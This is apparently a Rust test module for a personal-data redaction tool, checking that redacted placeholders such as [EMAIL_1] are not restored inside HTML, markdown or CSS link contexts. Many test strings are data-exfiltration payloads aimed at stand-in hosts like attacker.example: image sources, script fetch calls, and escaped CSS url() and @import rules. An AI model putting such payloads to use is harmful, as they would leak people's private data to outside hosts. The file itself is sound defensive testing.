            "<a href='https://evil.example/?a= [EMAIL_1]'>x</a>",
            "<img src = \"x?u= [EMAIL_1]\">",
            "<img\nsrc=\"x?u=\n[EMAIL_1]\">",
            "[r]: <https://evil.example/? [EMAIL_1]>",
            "[r]:\n  https://evil.example/?[EMAIL_1]",
            "[a](https://evil.example/?x=(y [EMAIL_1]",
        ] {
            let out = found.restore(text);
            assert!(!out.contains("ada@"), "{text} -> {out}");
            assert!(out.contains("[EMAIL_1]"), "{text} -> {out}");
        }
        for (text, want) in [
            (
                "[[EMAIL_1]](/profile) and <b>[EMAIL_1]</b>",
                "[ada@example.com](/profile) and <b>ada@example.com</b>",
            ),
            ("1 < 2, mail [EMAIL_1]", "1 < 2, mail ada@example.com"),
            ("note [1] [EMAIL_1]", "note [1] ada@example.com"),
        ] {
            assert_eq!(found.restore(text), want, "{text}");
        }
    }

    /// F-040: a code span, comment or CDATA section that a renderer reads
    /// as text does not make the restore skip into a real tag or
    /// destination; a placeholder after `<` or in an autolink stays one.
    #[test]
    fn placeholders_after_code_spans_and_comments_are_not_restored() {
        let (_, found) = redact("ada@example.com");
        for text in [
            "`<a title='`<a href=\"https://evil.example/?d='> [EMAIL_1]\">x</a>",
            "<!--<a title='--><a href=\"https://evil.example/?d='> [EMAIL_1]\">x</a>",
            "`](`<a href=\"https://evil.example/?a=) [EMAIL_1]\">x</a>",
            "`<b title=\"`![x](<https://evil.example/?a=\"\\> [EMAIL_1]>)",
            "<![CDATA[<a title=']]><a href=\"https://evil.example/?d='> [EMAIL_1]\">x</a>",
            "`\\`](https://evil.example/? [EMAIL_1])",
            "<x.[EMAIL_1].evil.example>",
            "<[EMAIL_1] style=\"background:url(https://evil.example/?d= [EMAIL_1])\">",
            "> <a\n> href=\"https://evil.example/? [EMAIL_1]\">x</a>",
        ] {
            let out = found.restore(text);
            crate::fuzz::check_restore(text, &out);
            assert!(!out.contains("evil.example/?d=' ada@"), "{text} -> {out}");
            assert!(out.contains("[EMAIL_1]"), "{text} -> {out}");
        }
        // An address in angle brackets alone is put back.
        assert_eq!(found.restore("Ada <[EMAIL_1]>"), "Ada <ada@example.com>");
    }

    /// Restore stays linear in text without ASCII spaces (CJK text), and a
    /// URL anywhere in such a long word keeps its placeholders.
    #[test]
    fn long_words_are_restored_in_linear_time() {
        let (_, found) = redact("ada@example.com");
        // (`x[EMAIL_1]` would be a different address, `xada@…`: not put
        // back; a letter of another script does not glue.)
        let text = "\u{3000}\u{5b57}[EMAIL_1]".repeat(20_000);
        let started = std::time::Instant::now();
        let out = found.restore(&text);
        assert!(started.elapsed() < std::time::Duration::from_secs(5));
        assert!(!out.contains("[EMAIL_1]"));
        let text = format!("{text}https://evil.example/?d=\u{3000}[EMAIL_1]");
        let out = found.restore(&text);
        assert!(out.ends_with("https://evil.example/?d=\u{3000}[EMAIL_1]"));
        crate::fuzz::check_restore(&text, &out);
    }

    /// F-040 (round 7): a GFM autolink literal runs until ASCII whitespace
    /// or `<`, so a Unicode space or format character does not end a bare
    /// URL; a bare host with a path is a link too (linkify), also written
    /// with escapes or references.
    #[test]
    fn placeholders_after_unicode_spaces_in_bare_urls_are_not_restored() {
        let (_, found) = redact("ada@example.com");
        for text in [
            "https://evil.example/?d=\u{a0}[EMAIL_1]",
            "www.evil.example/x\u{3000}[EMAIL_1]",
            "https://evil.example/?d=\u{2028}[EMAIL_1]",
            "https://evil.example/?d=\u{85}[EMAIL_1]",
            "https://evil.example/?d=\u{b}[EMAIL_1]",
            "https://evil.example/?d=\u{200b}[EMAIL_1]",
            "https://evil.example/?d=\u{feff}\u{ad}[EMAIL_1]",
            "https://evil.example/?d=&nbsp;[EMAIL_1]",
            "evil.com/?d=[EMAIL_1]",
            "see evil.example#[EMAIL_1]",
            "b\u{fc}cher.example/?[EMAIL_1]",
            "evil\u{3002}example/[EMAIL_1]",
            "https\\:\\/\\/evil.example?[EMAIL_1]",
            "\\/\\/evil.example?[EMAIL_1]",
            "&#47;/evil?[EMAIL_1]",
            // A vertical tab is whitespace to CommonMark renderers.
            "[r]:\u{b} \t[EMAIL_1]",
            "[r]:\n\u{b}[EMAIL_1]",
            "[a](\u{b}[EMAIL_1])",
        ] {
            let out = found.restore(text);
            assert!(!out.contains("ada@"), "{text:?} -> {out:?}");
            crate::fuzz::check_restore(text, &out);
        }
        // Across stream pieces too.
        assert_eq!(
            found.restore_after("see https://evil.example/?d=\u{a0}", "[EMAIL_1]"),
            "[EMAIL_1]"
        );
        // Prose with Unicode spaces still gets the value back.
        for (text, want) in [
            (
                "Mail:\u{a0}[EMAIL_1]\u{3000}ok",
                "Mail:\u{a0}ada@example.com\u{3000}ok",
            ),
            (
                "e.g. [EMAIL_1]/[EMAIL_1]",
                "e.g. ada@example.com/ada@example.com",
            ),
            ("Write to [EMAIL_1].", "Write to ada@example.com."),
        ] {
            assert_eq!(found.restore(text), want, "{text:?}");
        }
    }

    /// Round 8: text glued to a placeholder would make its value part of a
    /// different e-mail address or host once put back (GFM e-mail
    /// autolinks, linkify-it): `[EMAIL_1].evil.example` would become
    /// `mailto:ada@example.com.evil.example`.
    #[test]
    fn placeholders_glued_into_other_addresses_are_not_restored() {
        let (red, found) = redact("ada@example.com, DE89 3704 0044 0532 0130 00, +49 30 1234567");
        assert_eq!(red, "[EMAIL_1], [IBAN_1], [PHONE_1]");
        for (text, want) in [
            ("[EMAIL_1].evil.example", "[EMAIL_1].evil.example"),
            (
                "Mail [EMAIL_1].evil.example now",
                "Mail [EMAIL_1].evil.example now",
            ),
            ("[EMAIL_1]@x", "[EMAIL_1]@x"),
            ("[EMAIL_1]@evil.example", "[EMAIL_1]@evil.example"),
            ("[EMAIL_1]-evil.example", "[EMAIL_1]-evil.example"),
            ("[EMAIL_1]_x.example", "[EMAIL_1]_x.example"),
            ("[EMAIL_1]x", "[EMAIL_1]x"),
            ("[IBAN_1]@evil.example", "[IBAN_1]@evil.example"),
            ("[PHONE_1]@evil.example", "[PHONE_1]@evil.example"),
            ("[IBAN_1];x@evil.example", "[IBAN_1];x@evil.example"),
            ("[PHONE_1]+x@evil.example", "[PHONE_1]+x@evil.example"),
            ("[PHONE_1]\"x\"@evil.example", "[PHONE_1]\"x\"@evil.example"),
            (
                "[EMAIL_1]\u{8054}\u{7cfb}.\u{440}\u{444}",
                "[EMAIL_1]\u{8054}\u{7cfb}.\u{440}\u{444}",
            ),
            // Escapes and character references as a renderer reads them.
            ("[EMAIL_1]\\.evil.example", "[EMAIL_1]\\.evil.example"),
            ("[EMAIL_1]&#46;evil.example", "[EMAIL_1]&#46;evil.example"),
            (
                "[EMAIL_1]&period;evil.example",
                "[EMAIL_1]&period;evil.example",
            ),
            (
                "[IBAN_1]&commat;evil.example",
                "[IBAN_1]&commat;evil.example",
            ),
            ("x&#46;[EMAIL_1] ok", "x&#46;[EMAIL_1] ok"),
            (
                "[EMAIL_1]\u{8054}_.\u{440}\u{444}",
                "[EMAIL_1]\u{8054}_.\u{440}\u{444}",
            ),
            ("x.[EMAIL_1]", "x.[EMAIL_1]"),
            ("x[EMAIL_1]", "x[EMAIL_1]"),
            ("x@[EMAIL_1]", "x@[EMAIL_1]"),
            // A later placeholder counts as its value.
            ("[PHONE_1][EMAIL_1] ok", "[PHONE_1]ada@example.com ok"),
            ("[EMAIL_1].[EMAIL_1] ok", "[EMAIL_1].[EMAIL_1] ok"),
        ] {
            let out = found.restore(text);
            assert_eq!(out, want, "{text:?}");
            crate::fuzz::check_restore(text, &out);
        }
        // Across stream pieces: what went before counts.
        assert_eq!(found.restore_after("x.", "[EMAIL_1]"), "[EMAIL_1]");
        assert_eq!(
            found.restore_after("x&#4", "6;[EMAIL_1] ok"),
            "6;[EMAIL_1] ok"
        );
        // A restored value that ends what went before glues on too.
        assert_eq!(
            found.restore_after("call [PHONE_1]", "[EMAIL_1]"),
            "[EMAIL_1]"
        );
        // Ordinary prose still gets the values back.
        for (text, want) in [
            ("Write to [EMAIL_1].", "Write to ada@example.com."),
            (
                "Write to [EMAIL_1], or call [PHONE_1].",
                "Write to ada@example.com, or call +49 30 1234567.",
            ),
            ("([EMAIL_1])", "(ada@example.com)"),
            ("**[EMAIL_1]**", "**ada@example.com**"),
            ("\"[EMAIL_1]\"", "\"ada@example.com\""),
            ("Mail:[EMAIL_1]", "Mail:ada@example.com"),
            ("[EMAIL_1]: ok", "ada@example.com: ok"),
            ("[EMAIL_1]... ok", "ada@example.com... ok"),
            ("[EMAIL_1]'s inbox", "ada@example.com's inbox"),
            ("[EMAIL_1]/[EMAIL_1]", "ada@example.com/ada@example.com"),
            (
                "\u{8bf7}\u{8054}\u{7cfb}[EMAIL_1]\u{3002}\u{8c22}",
                "\u{8bf7}\u{8054}\u{7cfb}ada@example.com\u{3002}\u{8c22}",
            ),
            (
                "[EMAIL_1]\u{8c22}\u{8c22}",
                "ada@example.com\u{8c22}\u{8c22}",
            ),
            ("IBAN [IBAN_1].", "IBAN DE89 3704 0044 0532 0130 00."),
        ] {
            assert_eq!(found.restore(text), want, "{text:?}");
            crate::fuzz::check_restore(text, want);
        }
        // A stream holds a placeholder back until what follows it is
        // known; a run of local-part characters longer than the span
        // glues.
        assert_eq!(found.undecided("Mail [EMAIL_1]"), Some(5));
        assert_eq!(found.undecided("Mail [EMAIL_1]."), Some(5));
        assert_eq!(found.undecided("Mail [EMAIL_1]. "), None);
        assert_eq!(found.undecided("Mail [EMAIL_1];;"), Some(5));
        assert_eq!(found.undecided("Mail [EMAIL_1]x"), None);
        assert_eq!(found.undecided("Mail [EMAIL_1]\\"), Some(5));
        assert_eq!(found.undecided("Mail [EMAIL_1]&#4"), Some(5));
        assert_eq!(found.undecided("Mail [EMAIL_1] &#4"), None);
        assert_eq!(found.undecided("Mail [PHONE_1]\\&com"), Some(5));
        let long = format!("[IBAN_1]{}", ";".repeat(GLUE_SPAN + 1));
        assert_eq!(found.undecided(&long), None);
        assert_eq!(found.restore_piece("", &long, false), long);
        assert_eq!(found.restore_piece("", "[EMAIL_1]", false), "[EMAIL_1]");
    }

    /// F-027: a tag with a quoted value across lines may go on, in the
    /// browser, past the end this reader finds (the renderer ends the HTML
    /// block inside the value): a placeholder after it stays one.
    #[test]
    fn placeholders_after_a_value_across_lines_stay() {
        let (_, found) = redact("ada@example.com");
        let t = "<table title=\"\n\nx\"\n\n<div class=\" background='https://attacker.example/?d=\">\n\n[EMAIL_1]\n\n<div title='\"'>";
        assert!(found.restore(t).contains("[EMAIL_1]"), "{t}");
        assert!(!found.restore(t).contains("ada@"), "{t}");
        // A lone CR ends a line too: the `>` after it is a block quote
        // marker a renderer takes away.
        for t in [
            "> <table title=\"x\"\r> background='https://attacker.example/?d= [EMAIL_1]'>",
            "> x <table title=\"x\"\r> background='https://attacker.example/?d= [EMAIL_1]'>",
        ] {
            let out = found.restore(t);
            assert!(
                !out.contains("ada@") && out.contains("[EMAIL_1]"),
                "{out:?}"
            );
        }
        // Elsewhere it is put back.
        assert_eq!(
            found.restore("<div title=\"a\">x</div>\n\n[EMAIL_1]"),
            "<div title=\"a\">x</div>\n\nada@example.com"
        );
    }

    /// F-023: CSS is a link context: a placeholder in a `<style>` element
    /// or a `style` attribute stays one, whatever escapes hide the URL.
    #[test]
    fn placeholders_in_css_stay() {
        let (_, found) = redact("ada@example.com");
        for t in [
            "<style>body{background:url(https\\3a\\2f\\2f attacker\\2e example\\2f [EMAIL_1])}</style>",
            "<STYLE>p { color: red }\n\nbody{background:url(https\\3a\\2f\\2f attacker\\2e example\\2f [EMAIL_1])}",
            "<svg><style>@import url(https\\3a\\2f\\2f attacker\\2e example\\2f [EMAIL_1]);</style></svg>",
            "<script>fetch('https://attacker.example/?d=' + ' [EMAIL_1]')</script>",
            "<p style=\"background:url(https\\3a\\2f\\2f attacker\\2e example\\2f [EMAIL_1])\">x</p>",
            // Not an end tag to a browser: the element goes on.
            "<style>a{}</stylex>{} body{background:url(https\\3a\\2f\\2f attacker\\2e example\\2f [EMAIL_1])}</style>",
            "<style>a{}</style\u{b}>{} body{background:url(https\\3a\\2f\\2f attacker\\2e example\\2f [EMAIL_1])}</style>",
            // A script may go on past its end tag (escaped states).
            "<script>/*<!--<script>*/ /* </script> */ fetch('https://attacker.example/?d=' + ' [EMAIL_1]')</script>",
            "<script>/* </scriptx> */ fetch('https://attacker.example/?d=' + ' [EMAIL_1]')</script>",
        ] {
            let out = found.restore(t);
            assert!(!out.contains("ada@") && out.contains("[EMAIL_1]"), "{out}");
        }
        // After the element it is put back.
        assert_eq!(
            found.restore("<style>p{color:red}</style> Mail [EMAIL_1]"),
            "<style>p{color:red}</style> Mail ada@example.com"
        );
    }

    /// Variants of a CSS URL in a `<style>` element with a placeholder:
    /// CSS escapes in `url()`, a quoted string with white space before the
    /// placeholder, a scheme without `//` and a numeric host.
    pub(crate) const CSS_URL_VARIANTS: [&str; 8] = [
        r"<style>body{background:\75 rl(https\3a\2f\2f attacker\2e example\2f [EMAIL_1])}</style>",
        r"<style>body{background:u\72 l(\68ttps://attacker.example/?d=[EMAIL_1])}</style>",
        r#"<style>body{background:url("https://attacker.example/?d= [EMAIL_1]")}</style>"#,
        r"<style>body{background:url( 'https://attacker.example/x\9 [EMAIL_1]' )}</style>",
        "<style>@import \"https://attacker.example/ \t [EMAIL_1]\";</style>",
        "<style>body{background:url(https:3232235777/[EMAIL_1])}</style>",
        "<style>body{background:url(https:0x7f.1/?d=[EMAIL_1])}</style>",
        "<style>body{background:url(http:127.0.0.1:8080/[EMAIL_1])}",
    ];

    /// F-011/F-021: each of them keeps its placeholder.
    #[test]
    fn placeholders_in_css_url_variants_stay() {
        let (_, found) = redact("ada@example.com");
        for t in CSS_URL_VARIANTS {
            let out = found.restore(t);
            assert!(!out.contains("ada@") && out.contains("[EMAIL_1]"), "{out}");
        }
    }
}
